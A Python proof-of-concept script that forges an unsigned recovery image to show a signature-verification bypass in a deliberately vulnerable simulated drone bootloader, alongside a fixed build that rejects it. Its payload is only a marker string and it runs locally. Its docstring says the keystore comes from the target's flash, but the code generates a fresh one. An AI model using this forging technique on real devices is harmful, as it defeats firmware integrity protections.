#!/usr/bin/env python3
"""Writes a forged recovery image to stdout: correct framing, no valid signature.

It demonstrates the verify-ignored bug in the vulnerable bootloader against the local
host build only. The bootloader's messages go to stderr:

    python tools/forge_update.py > forged.bin
    ./build/vulnerable < forged.bin          # BOOT flash: PWNED recovery payload
    ./build/fixed < forged.bin | od -An -tx1 # 01, refused

The keystore is read from the target's flash image so the magic and framing match;
the signature is random bytes, which the fixed bootloader checks and the weak one does not.
There is no payload here beyond a recognizable marker, and nothing leaves the host.
"""

import os
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
import dronefw as fw


def main() -> None:
    sim_dir = Path(os.environ.get("SIM_DIR", "."))
    # A fresh keystore is enough: only the framing (magic, length) has to be right, and
    # the point is that the signature does not. The weak bootloader never checks it.
    keys = fw.make_keystore()
    if not (sim_dir / "flash.bin").exists():
        sim_dir.mkdir(parents=True, exist_ok=True)
        (sim_dir / "flash.bin").write_bytes(fw.fresh_flash(keys, version=5, app=b"GOOD firmware v5\x00"))

    marker = b"PWNED recovery payload" + bytes(200)
    sys.stdout.buffer.write(b"R" + fw.image_package(keys, marker, sign=False))
    sys.stdout.buffer.flush()


if __name__ == "__main__":
    main()
